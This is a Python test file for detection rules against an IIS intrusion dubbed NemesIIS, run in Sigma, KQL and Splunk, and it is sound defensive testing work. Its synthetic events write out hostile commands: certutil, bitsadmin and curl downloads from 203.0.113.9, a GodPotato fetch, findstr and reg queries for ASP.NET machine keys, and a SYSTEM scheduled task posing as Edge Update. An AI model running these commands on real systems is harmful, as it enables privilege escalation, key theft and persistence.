"""Detection rule tests: synthetic events, every rule, every engine.

Unit events: hand-picked events, each naming the rules that must match it. In every
engine, each rule must match exactly those events and no others.

Scenario (--scenario): four weeks of synthetic telemetry from a small estate (8 servers,
20 workstations) with one NemesIIS intrusion (tests/scenario_enterprise.py, about
280,000 events). Every form must return the same matches, every attack event must be
caught by exactly the rules it names, and strong rules must not fire on its normal
activity. Prints each rule's hits.

Engines (all required unless --sigma-only):
- Sigma: each rule converted by pySigma to SQL and run in SQLite.
- KQL: the Defender XDR and Sentinel queries in the Kusto emulator (--kusto URL).
- SPL: the Splunk queries in Splunk (--splunk URL, admin password in SPLUNK_PASSWORD).

Static checks: every rule exists in all four forms; each IOC rule holds exactly the IPs,
domains and hashes in references/indicators.md; the w3wp.exe child lists match the host
check's lists; every rule named by an event exists.

    pip install 'pysigma>=1.0,<2' pysigma-backend-sqlite
    python3 tests/test_detections.py --sigma-only
    python3 tests/test_detections.py --scenario --kusto http://127.0.0.1:18080 --splunk https://127.0.0.1:18089

The Kusto emulator and Splunk run locally in Docker:

    docker run -d --name kusto -e ACCEPT_EULA=Y -p 127.0.0.1:18080:8080 \\
        mcr.microsoft.com/azuredataexplorer/kustainer-linux:latest
    docker run -d --name splunk -e SPLUNK_PASSWORD -e SPLUNK_START_ARGS=--accept-license \\
        -e SPLUNK_GENERAL_TERMS=--accept-sgt-current-at-splunk-com \\
        -p 127.0.0.1:18089:8089 splunk/splunk:latest
"""
import argparse
import collections
import os
import re
import sys
import types

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import detection_engines as de  # noqa: E402

ROOT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..")
DET = de.DET
FORMS = de.FORMS

VBC = "proc_creation_win_nemesiis_w3wp_vbc"
MARKER = "proc_creation_win_nemesiis_marker_strings"
CANARY = "proc_creation_win_nemesiis_cmd_canary"
SHELL = "proc_creation_win_nemesiis_w3wp_shell"
TASK_CLI = "proc_creation_win_nemesiis_edge_task_lookalike"
TASK_EVT = "win_security_nemesiis_edge_task_lookalike"
POTATO = "proc_creation_win_nemesiis_godpotato"
HASHES = "proc_creation_win_nemesiis_ioc_hashes"
VTI = "file_event_win_nemesiis_vti_webshell"
FILES = "file_event_win_nemesiis_post_exploitation_files"
IP = "net_connection_win_nemesiis_ioc_ip"
DNS = "dns_query_win_nemesiis_ioc_domain"
DOWNLOAD = "proc_creation_win_nemesiis_w3wp_download_tool"
COMPILER = "proc_creation_win_nemesiis_w3wp_compiler_cmdline"
UNUSUAL = "proc_creation_win_nemesiis_w3wp_unusual_child"
TOOLS = "file_event_win_nemesiis_tooling_on_disk"
KEYS = "proc_creation_win_nemesiis_machinekey_theft"
LAUNCHER = "proc_creation_win_nemesiis_w3wp_payload_launcher"
WORM_TASK = "win_security_nemesiis_autohunt_task"

W3WP = r"C:\Windows\System32\inetsrv\w3wp.exe"
W3WP_CLI = r'c:\windows\system32\inetsrv\w3wp.exe -ap "DefaultAppPool" -v "v4.0"'
CMD = r"C:\Windows\System32\cmd.exe"
PS_IMAGE = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
NET = r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319"
TEMP_ASPNET = NET + r"\Temporary ASP.NET Files\root\5d8a1c2f\0b7e44a1"


def proc(case, image, cmdline, expect, parent=W3WP, parent_cli=W3WP_CLI, orig="", hashes="", audit=None):
    """audit: "xml" or "classic" sends the event to Splunk as Security 4688 with those field names."""
    return dict(TestCase=case, kind="process", Image=image, CommandLine=cmdline, ParentImage=parent,
                ParentCommandLine=parent_cli, OriginalFileName=orig, Hashes=hashes, audit=audit, expect=expect)


def file(case, path, writer, expect, action="FileCreated"):
    return dict(TestCase=case, kind="file", TargetFilename=path, Image=writer, action=action, expect=expect)


EVENTS = [
    # A normal page compile and a NemesIIS compile look the same, so this rule is medium.
    proc("P01", NET + r"\vbc.exe", NET + r'\vbc.exe /noconfig @"' + TEMP_ASPNET + r'\x1y2z3.cmdline"', [VBC],
         audit="xml"),
    proc("P02", NET + r"\csc.exe", NET + r'\csc.exe /noconfig @"' + TEMP_ASPNET + r'\a4b5c6.cmdline"', []),
    proc("P03", CMD, "cmd.exe /c set /a 7331*3 & echo NEMESIIS-CMD-BEGIN", [CANARY, MARKER, SHELL], audit="xml"),
    proc("P04", CMD, r"cmd.exe /c whoami > C:\Windows\Temp\o_a1B2c3.txt 2>&1", [CANARY, SHELL]),
    proc("P05", CMD, r"cmd.exe /c dir C:\inetpub", [SHELL], audit="classic"),
    proc("P06", CMD, "cmd.exe /c set /a x=1+1", [], parent=r"C:\Windows\System32\services.exe",
         parent_cli=r"C:\Windows\system32\services.exe"),
    proc("P07", r"C:\Windows\System32\whoami.exe", "whoami /all", [SHELL]),
    proc("P08", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell -enc AAAA", [MARKER],
         parent=CMD, parent_cli="cmd.exe /c echo __NEM_7f3a & powershell -enc AAAA"),
    # Markers are matched as published, in upper case.
    proc("P09", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
         'powershell.exe -c "echo nemesiis-rce"', [SHELL]),
    proc("P10", r"C:\Windows\System32\schtasks.exe",
         r'schtasks.exe /Create /SC MINUTE /TN MicrosoftEdgeUpdateTask3fA9 /TR "C:\ProgramData\MicrosoftEdgeUpdate.cmd" /RU SYSTEM /F',
         [TASK_CLI], parent=CMD, parent_cli="cmd.exe /c schtasks", orig="schtasks.exe", audit="classic"),
    proc("P11", r"C:\Windows\System32\schtasks.exe",
         r"schtasks.exe /Create /TN MicrosoftEdgeUpdateTaskMachineCore /XML C:\Temp\edge.xml",
         [], parent=CMD, parent_cli="cmd.exe", orig="schtasks.exe"),
    proc("P12", r"C:\Windows\System32\schtasks.exe", "schtasks.exe /Query /TN MicrosoftEdgeUpdateTask3fa9",
         [], parent=CMD, parent_cli="cmd.exe", orig="schtasks.exe"),
    proc("P21", r"C:\Windows\System32\schtasks.exe", "schtasks.exe /create /tn MicrosoftEdgeUpdateTask12345 /tr x.cmd",
         [], parent=CMD, parent_cli="cmd.exe", orig="schtasks.exe"),
    proc("P13", r"C:\ProgramData\st.exe", 'st.exe /create /tn "MicrosoftEdgeUpdateTaskbeef" /tr x.cmd',
         [TASK_CLI], parent=CMD, parent_cli="cmd.exe", orig="schtasks.exe"),
    proc("P14", r"C:\Windows\System32\certutil.exe",
         r"certutil.exe -urlcache -split -f https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe C:\Windows\Temp\gp.exe",
         [POTATO], parent=CMD, parent_cli="cmd.exe", orig="CertUtil.exe"),
    proc("P15", r"C:\Windows\Temp\gp.exe", r'C:\Windows\Temp\gp.exe -cmd "cmd /c whoami"', [POTATO],
         parent=CMD, parent_cli="cmd.exe"),
    proc("P16", r"C:\Windows\System32\certutil.exe",
         r"certutil.exe -urlcache -split -f http://pki.example.com/root.crl C:\Temp\root.crl", [],
         parent=CMD, parent_cli="cmd.exe", orig="CertUtil.exe"),
    # Sysmon writes hashes in upper case; the pack lists them in lower case.
    proc("P17", r"C:\ProgramData\FinalNimAgent.exe", r"C:\ProgramData\FinalNimAgent.exe", [HASHES],
         parent=CMD, parent_cli="cmd.exe",
         hashes="MD5=0123456789ABCDEF0123456789ABCDEF,SHA256=7AE476E5512CFC5A1B8E43047FFD4E9D04B0E5D4BA80DB5E1C0F3C99F655EBFE"),
    proc("P18", r"C:\Windows\System32\notepad.exe", "notepad.exe", [], parent=r"C:\Windows\explorer.exe",
         parent_cli="explorer.exe",
         hashes="MD5=00000000000000000000000000000000,SHA256=" + "AB" * 32),
    proc("P19", r"C:\Windows\System32\certutil.exe", r"certutil -urlcache -f http://203.0.113.9/a.exe a.exe",
         [DOWNLOAD], orig="CertUtil.exe"),
    proc("P20", CMD, "cmd.exe /c echo x > o_abc.txt", [SHELL]),
    # A compile that is not a page compile; one with no command line logged is left out.
    proc("P22", NET + r"\csc.exe", NET + r"\csc.exe /out:C:\Windows\Temp\x.dll C:\Windows\Temp\x.cs", [COMPILER],
         audit="xml"),
    proc("P23", NET + r"\vbc.exe", "", [VBC]),
    proc("P24", r"C:\Program Files\wkhtmltopdf\bin\wkhtmltopdf.exe", "wkhtmltopdf.exe --quiet - -", [UNUSUAL],
         audit="classic"),
    proc("P25", r"C:\Windows\System32\WerFault.exe", "WerFault.exe -u -p 4242 -s 512", []),
    proc("P26", r"C:\Windows\System32\bitsadmin.exe", r"bitsadmin /transfer j http://203.0.113.9/a C:\Temp\a",
         [DOWNLOAD], audit="xml"),
    proc("P27", CMD, "cmd.exe /c echo __NEM_9c1d & whoami", [MARKER, SHELL]),
    proc("P28", r"C:\Windows\System32\whoami.exe", "whoami", [MARKER], parent=CMD,
         parent_cli="cmd.exe /c echo NEMESIIS-RCE & whoami"),
    # A marker outside the w3wp.exe tree, and the pack's own scripts, are not hits.
    proc("P29", r"C:\Windows\System32\notepad.exe", r"notepad.exe C:\Users\bob\NEMESIIS-notes.txt", [],
         parent=r"C:\Windows\explorer.exe", parent_cli="explorer.exe"),
    proc("P30", PS_IMAGE, r"powershell -ExecutionPolicy Bypass -File .\scripts\nemesiis_host_check.ps1 -Json", [],
         parent=CMD, parent_cli=r"cmd.exe /c powershell -File .\scripts\nemesiis_host_check.ps1"),
    proc("P31", r"C:\Users\Public\GodPotato-NET4.exe", 'GodPotato-NET4.exe -cmd "whoami"', [POTATO],
         parent=CMD, parent_cli="cmd.exe"),
    proc("P32", r"C:\Windows\System32\certutil.exe", r"certutil -urlcache -f http://203.0.113.9/g C:\Windows\Temp\gp.exe",
         [POTATO], parent=CMD, parent_cli="cmd.exe", orig="CertUtil.exe"),
    proc("P33", r"C:\ProgramData\cu.exe", "cu.exe -urlcache -f https://203.0.113.9/GodPotato-NET4.exe x.exe", [POTATO],
         parent=CMD, parent_cli="cmd.exe", orig="CertUtil.exe"),
    # Compilers started by a build, not by the IIS worker process.
    proc("P34", NET + r"\csc.exe", r"csc.exe /out:obj\Release\App.dll *.cs", [],
         parent=r"C:\Program Files\Microsoft Visual Studio\2022\MSBuild\Current\Bin\MSBuild.exe", parent_cli="MSBuild.exe"),
    proc("P35", NET + r"\vbc.exe", r"vbc.exe /out:obj\Release\App.dll *.vb", [],
         parent=r"C:\Program Files\Microsoft Visual Studio\2022\MSBuild\Current\Bin\MSBuild.exe", parent_cli="MSBuild.exe"),
    proc("P36", CMD, "cmd.exe /c whoami > o_a1B2c3.txt", [CANARY, SHELL]),
    proc("P37", r"C:\Windows\System32\schtasks.exe", "schtasks.exe /create /tn MicrosoftEdgeUpdateTask3fa9_x /tr x.cmd",
         [], parent=CMD, parent_cli="cmd.exe", orig="schtasks.exe"),
    proc("P38", r"C:\Windows\System32\curl.exe", "curl -s -o C:\\Temp\\a http://203.0.113.9/a", [DOWNLOAD]),
    # Machine-key theft, as published (Zscaler), and run outside the w3wp.exe tree.
    proc("P39", CMD, r'cmd.exe /c (echo NEMESIIS1qj1n00&findstr /s /i /c:"machineKey" "C:\Windows\Microsoft.NET'
         r'\Framework64\v4.0.30319\Config\*.config"&whoami /user) > C:\Windows\TEMP\o_yc0biw.txt 2>&1',
         [KEYS, MARKER, CANARY, SHELL], audit="xml"),
    proc("P40", r"C:\Windows\System32\reg.exe", r"reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys /s",
         [KEYS], parent=CMD, parent_cli="cmd.exe"),
    proc("P41", r"C:\Windows\System32\inetsrv\appcmd.exe", "appcmd.exe list config /section:system.web/machineKey",
         [KEYS], parent=CMD, parent_cli="cmd.exe", audit="classic"),
    proc("P42", r"C:\Windows\System32\findstr.exe", r"findstr /si /m password C:\inetpub\wwwroot\*", [],
         parent=CMD, parent_cli="cmd.exe"),
    proc("P43", r"C:\Windows\System32\inetsrv\appcmd.exe", "appcmd.exe list config /section:system.web/compilation",
         [], parent=CMD, parent_cli="cmd.exe"),
    # Payload launchers: MSBuild and Notepad under the IIS worker, the Autohunt loader, Sorry's DeviceHealth project.
    proc("P44", NET + r"\MSBuild.exe", "MSBuild.exe", [LAUNCHER], audit="xml"),
    proc("P45", r"C:\Windows\System32\notepad.exe", "notepad.exe", [LAUNCHER]),
    proc("P46", r"C:\Windows\Temp\iis.exe", r"C:\Windows\Temp\iis.exe", [LAUNCHER], audit="classic"),
    proc("P47", r"C:\ProgramData\iisadmin.exe.exe", r"C:\ProgramData\iisadmin.exe.exe", [LAUNCHER]),
    proc("P48", NET + r"\MSBuild.exe",
         r'MSBuild.exe /nologo /v:q /nr:false /m:1 "C:\ProgramData\DeviceHealth_4fa56c1087\project.xml"', [LAUNCHER],
         parent=r"C:\Windows\System32\svchost.exe", parent_cli=r"C:\Windows\system32\svchost.exe -k netsvcs -p -s Schedule"),
    proc("P49", NET + r"\MSBuild.exe", r"MSBuild.exe C:\src\App\App.sln /p:Configuration=Release", [],
         parent=r"C:\Program Files\Microsoft Visual Studio\2022\Common7\IDE\devenv.exe", parent_cli="devenv.exe"),
    # Markers of later variants that do not print NEMESIIS.
    proc("P50", CMD, r"cmd.exe /c whoami > %TEMP%\kh_of1a2b 2> %TEMP%\kh_ef1a2b & echo KH-END>>%TEMP%\kh_of1a2b",
         [MARKER, SHELL]),
    proc("P51", CMD, "cmd.exe /c hostname & echo ENDNMSS", [MARKER, SHELL]),
    proc("P52", CMD, "cmd.exe /c echo NMSXMARK", [MARKER, SHELL]),
    file("F01", r"C:\inetpub\wwwroot\_vti_a3f9c1.aspx", W3WP, [VTI]),
    file("F02", r"C:\inetpub\wwwroot\_vti_cnf\default.aspx", W3WP, []),
    file("F03", r"C:\inetpub\wwwroot\_vti_A3F9C1.ASPX", CMD, [VTI]),
    file("F04", r"C:\Windows\Temp\o_Xy12Ab.txt", CMD, [FILES]),
    # The pack names the output file pattern only, whoever writes it.
    file("F05", r"C:\Users\alice\o_report.txt", r"C:\Windows\System32\notepad.exe", [FILES]),
    file("F06", r"C:\ProgramData\MicrosoftEdgeUpdate.cmd", CMD, [FILES]),
    file("F07", r"C:\ProgramData\1a2b3c4d_svc.cmd", CMD, [FILES]),
    file("F08", r"C:\Windows\Temp\gp.exe", r"C:\Windows\System32\certutil.exe", [FILES]),
    file("F09", r"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe",
         r"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe", []),
    file("F10", r"C:\Users\bob\Downloads\GodPotato-NET4.exe", r"C:\Windows\explorer.exe", [FILES]),
    file("F11", r"C:\ProgramData\1a2b3c4d_svc.cmd.bak", CMD, []),
    file("F12", r"C:\Users\admin\Downloads\Invoke-ConPtyShell.ps1", PS_IMAGE, [TOOLS]),
    file("F13", r"C:\cygwin64\bin\bash.exe", r"C:\Users\admin\Downloads\setup-x86_64.exe", [TOOLS]),
    file("F14", r"C:\Program Files\Git\usr\bin\bash.exe", r"C:\Users\admin\Downloads\Git-2.47.0-64-bit.exe", []),
    file("F15", r"C:\Temp\NukeRAT\client.exe", PS_IMAGE, [TOOLS]),
    file("F16", r"C:\Users\alice\demo_backup.txt", r"C:\Windows\System32\notepad.exe", []),
    file("F17", r"C:\Windows\Temp\o_a1B2c3d.txt", CMD, []),
    file("F18", r"C:\ProgramData\backup01_svc.cmd", CMD, []),
    # Deleting a planted file is not a new hit; the rules see file creation, as Sysmon event 11 does.
    file("F19", r"C:\Windows\Temp\o_Xy12Ab.txt", CMD, [], action="FileDeleted"),
    file("F20", r"C:\inetpub\wwwroot\_vti_bin123.aspx", W3WP, []),
    file("F21", r"C:\inetpub\wwwroot\_vti_a3f9c1d.aspx", W3WP, []),
    file("F22", r"C:\cygwin\bin\ls.exe", r"C:\Users\admin\Downloads\setup-x86.exe", [TOOLS]),
    dict(TestCase="N01", kind="network", DestinationIp="149.56.17.168", expect=[IP]),
    dict(TestCase="N02", kind="network", DestinationIp="8.8.8.8", expect=[]),
    dict(TestCase="N03", kind="network", DestinationIp="45.39.198.181", expect=[]),
    # A listed address connecting in is the source, not the destination.
    dict(TestCase="N04", kind="network", DestinationIp="10.20.1.5", SourceIp="149.56.17.168", inbound=True, expect=[]),
    dict(TestCase="D01", kind="dns", QueryName="c05.45-39-198-18.sslip.io", expect=[DNS]),
    dict(TestCase="D02", kind="dns", QueryName="KAQUANHAO.oss-cn-hongkong.aliyuncs.com", expect=[DNS]),
    dict(TestCase="D03", kind="dns", QueryName="other.sslip.io", expect=[]),
    dict(TestCase="T01", kind="task", TaskName=r"\MicrosoftEdgeUpdateTask3fa9", expect=[TASK_EVT]),
    dict(TestCase="T02", kind="task", TaskName=r"\MicrosoftEdgeUpdateTaskMachineUA", expect=[]),
    # Classic (non-XML) Windows events reach Splunk as Task_Name, not TaskName.
    dict(TestCase="T03", kind="task", TaskName=r"\MicrosoftEdgeUpdateTaskBEEF", classic=True, expect=[TASK_EVT]),
    dict(TestCase="T04", kind="task", TaskName=r"\MicrosoftEdgeUpdateTask12345", expect=[]),
    dict(TestCase="T05", kind="task", TaskName=r"\MicrosoftEdgeUpdateTask3fa9", event_id=4702, expect=[]),
    dict(TestCase="T06", kind="task", TaskName=r"\WinDefUpd", expect=[WORM_TASK]),
    dict(TestCase="T07", kind="task", TaskName=r"\WinDefUpdBoot", classic=True, expect=[WORM_TASK]),
    dict(TestCase="T08", kind="task", TaskName=r"\WinDefUpdate", expect=[]),
]


def expected(rule):
    return {e["TestCase"] for e in EVENTS if rule in e["expect"]}


# --- Static checks -----------------------------------------------------------------------------

def check_forms():
    problems = []
    names = set(de.rules())
    for form, ext in FORMS.items():
        have = {f[:-len(ext)] for f in os.listdir(os.path.join(DET, form)) if f.endswith(ext)}
        problems += [f"{form}: missing {n}{ext}" for n in sorted(names - have)]
        problems += [f"{form}: {n}{ext} has no Sigma rule" for n in sorted(have - names)]
    problems += [f"{r}: no synthetic event is expected to match it" for r in names if not expected(r)]
    return problems


def check_expectations(events):
    """Every rule an event names exists, and every TestCase id is unique."""
    names = set(de.rules())
    problems = [f"{e['TestCase']}: no rule named {r}" for e in events for r in e.get("expect", []) if r not in names]
    dupes = [i for i, n in collections.Counter(e["TestCase"] for e in events).items() if n > 1]
    return problems + [f"TestCase {i} is used more than once" for i in dupes]


def body(form, rule):
    """The rule's logic, without its comments and descriptions."""
    text = de.read(form, rule)
    if form == "sigma":
        return text[text.index("\ndetection:"):text.index("\nfalsepositives:")]
    if form == "splunk":
        return re.sub(r"```.*?```", "", text, flags=re.S)
    return "\n".join(line for line in text.splitlines() if not line.lstrip().startswith("//"))


def check_indicators():
    """Each IOC rule holds exactly the IPs, domains and hashes in indicators.md, in every form."""
    with open(os.path.join(ROOT, "references", "indicators.md"), encoding="utf-8") as f:
        rows = [[c.strip() for c in line.split("|")[1:3]] for line in f if line.startswith("| ")]
    listed = {k: {v.lower() for v, kind in rows if kind == k} for k in ("IP", "Domain", "SHA-256")}
    find = {"IP": (IP, r"(?<![\d.])\d{1,3}(?:\.\d{1,3}){3}(?![\d.])"),
            "Domain": (DNS, r"[\"']([a-z0-9-]+(?:\.[a-z0-9-]+)+)[\"']"),
            "SHA-256": (HASHES, r"(?<![0-9a-f])[0-9a-f]{64}(?![0-9a-f])")}
    problems = [f"indicators.md: no {k} rows found; has the table format changed?" for k, v in listed.items() if not v]
    for kind, (rule, pattern) in find.items():
        for form in FORMS:
            found = set(re.findall(pattern, body(form, rule).lower()))
            problems += [f"{form}/{rule}: missing {kind} {v}" for v in sorted(listed[kind] - found)]
            problems += [f"{form}/{rule}: {kind} {v} is not in indicators.md" for v in sorted(found - listed[kind])]
    return problems


def check_process_lists():
    """The w3wp.exe child lists match the host check's lists, in every form."""
    with open(os.path.join(ROOT, "scripts", "nemesiis_host_check.ps1"), encoding="utf-8") as f:
        ps = f.read()
    lists = {n: set(re.findall(r"'([\w.]+\.exe)'", re.search(rf"^\${n} = (.+)$", ps, re.M).group(1)))
             for n in ("normal", "downloaders", "shells", "payloads")}
    want = {SHELL: lists["shells"], DOWNLOAD: lists["downloaders"], LAUNCHER: lists["payloads"],
            UNUSUAL: lists["normal"] | lists["downloaders"] | lists["shells"] | lists["payloads"]}
    problems = []
    for rule, names in want.items():
        for form in FORMS:
            got = set(re.findall(r"[\w.-]+\.exe", body(form, rule).lower())) - {"w3wp.exe"}
            if got != names:
                problems.append(f"{form}/{rule}: differs from the host check: extra {sorted(got - names)}, "
                                f"missing {sorted(names - got)}")
    return problems


# --- Running and judging -----------------------------------------------------------------------

def run_engines(events, args):
    results = de.run_sigma(events)
    print("  Sigma (pySigma -> SQLite): run")
    if args.kusto:
        results.update(de.run_kql(args.kusto.rstrip("/"), events))
        print("  KQL (Kusto emulator): run")
    if args.splunk:
        results.update(de.run_spl(args.splunk.rstrip("/"), os.environ["SPLUNK_PASSWORD"], events))
        print("  SPL (Splunk): run")
    return results


def judge_unit(results, forms):
    failed = 0
    missing = {(f, r) for f in forms for r in de.rules()} - set(results)
    for form, rule in sorted(missing):
        failed += 1
        print(f"  FAIL {form}/{rule}: no result from the engine")
    for (form, rule), got in sorted(results.items()):
        want = expected(rule)
        if got != want:
            failed += 1
            print(f"  FAIL {form}/{rule}: missed {sorted(want - got)}, unexpected {sorted(got - want)}")
    print(f"unit: {len(results) - failed}/{len(results)} rule runs matched exactly\n")
    return failed


def judge_scenario(events, results):
    by_id = {e["TestCase"]: e for e in events}
    attack = {i for i, e in by_id.items() if e.get("attack")}
    forms = sorted({f for f, _ in results})
    failed = 0
    print(f"{'rule':52} {'level':8} {'attack':>8} {'benign':>7}  benign hits by host")
    for rule in de.rules():
        sets = {f: results[(f, rule)] for f in forms}
        ref = sets["sigma"]
        for f, got in sets.items():
            if got != ref:
                failed += 1
                print(f"  FAIL {f}/{rule} disagrees with Sigma: only here {sorted(got - ref)[:5]}, "
                      f"missing {sorted(ref - got)[:5]}")
        labelled = {i for i in attack if rule in by_id[i]["expect"]}
        caught, benign = ref & attack, ref - attack
        hosts = collections.Counter(by_id[i]["host"] for i in benign)
        lvl = de.level(rule)
        print(f"{rule:52} {lvl:8} {len(caught & labelled):>3}/{len(labelled):<4} {len(benign):>7}  "
              + ", ".join(f"{h} {n}" for h, n in hosts.most_common()))
        if caught != labelled:
            failed += 1
            print(f"  FAIL missed attack events {sorted(labelled - caught)}, also matched {sorted(caught - labelled)}")
        if benign and lvl in ("high", "critical"):
            failed += 1
            print(f"  FAIL strong rule fired on normal activity, e.g. {[by_id[i] for i in sorted(benign)[:2]]}")
    gaps = collections.Counter(
        f"{e['host']} {e['kind']}: " + (de.leaf(e.get("TargetFilename") or e.get("Image", ""))
                                        or e.get("DestinationIp") or e.get("QueryName", ""))
        for e in events if e.get("attack") and not e["expect"])
    print("\nattack steps no rule is meant to catch:")
    for what, n in gaps.most_common():
        print(f"  {n:>4} x {what}")
    first = min((by_id[i]["time"] for (f, _), got in results.items() if f == "sigma" for i in got & attack), default=None)
    print(f"\nfirst alert on the intrusion: {first}  (intrusion starts 2026-12-09 21:14:02 UTC)")
    print(f"scenario: {'all checks passed' if not failed else f'{failed} failure(s)'} over {len(events)} events, "
          f"{len(attack)} of them attack, engines {', '.join(forms)}\n")
    return failed


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--kusto", help="Kusto emulator URL, e.g. http://127.0.0.1:18080")
    ap.add_argument("--splunk", help="Splunk management URL, e.g. https://127.0.0.1:18089")
    ap.add_argument("--scenario", action="store_true", help="run the four-week enterprise scenario too")
    ap.add_argument("--sigma-only", action="store_true", help="run only the Sigma rules; KQL and SPL are not tested")
    args = ap.parse_args()
    if not args.sigma_only and not (args.kusto and args.splunk):
        sys.exit("Give --kusto and --splunk to test every form, or --sigma-only to test the Sigma rules alone")
    if args.splunk and not os.environ.get("SPLUNK_PASSWORD"):
        sys.exit("Set SPLUNK_PASSWORD to the Splunk admin password")
    forms = ["sigma"] + (["kql/defender_xdr", "kql/sentinel"] if args.kusto else []) + (["splunk"] if args.splunk else [])

    problems = check_forms() + check_indicators() + check_process_lists() + check_expectations(EVENTS)
    for p in problems:
        print(f"  FAIL {p}")
    print(f"static checks: {'all passed' if not problems else f'{len(problems)} problem(s)'}\n")
    failed = len(problems)

    print("unit events:")
    failed += judge_unit(run_engines(EVENTS, args), forms)
    if args.scenario:
        import scenario_enterprise
        names = types.SimpleNamespace(VBC=VBC, CANARY=CANARY, MARKER=MARKER, SHELL=SHELL, FILES=FILES, VTI=VTI,
                                      POTATO=POTATO, TASK_CLI=TASK_CLI, TASK_EVT=TASK_EVT, DNS=DNS, IP=IP,
                                      HASHES=HASHES, DOWNLOAD=DOWNLOAD, COMPILER=COMPILER, UNUSUAL=UNUSUAL,
                                      TOOLS=TOOLS, KEYS=KEYS, LAUNCHER=LAUNCHER, WORM_TASK=WORM_TASK)
        events = scenario_enterprise.generate(names)
        print(f"enterprise scenario ({len(events)} events):")
        for p in check_expectations(events):
            failed += 1
            print(f"  FAIL {p}")
        failed += judge_scenario(events, run_engines(events, args))

    print(("FAILED" if failed else "ALL PASSED") + f" (forms tested: {', '.join(forms)})")
    sys.exit(1 if failed else 0)


if __name__ == "__main__":
    main()
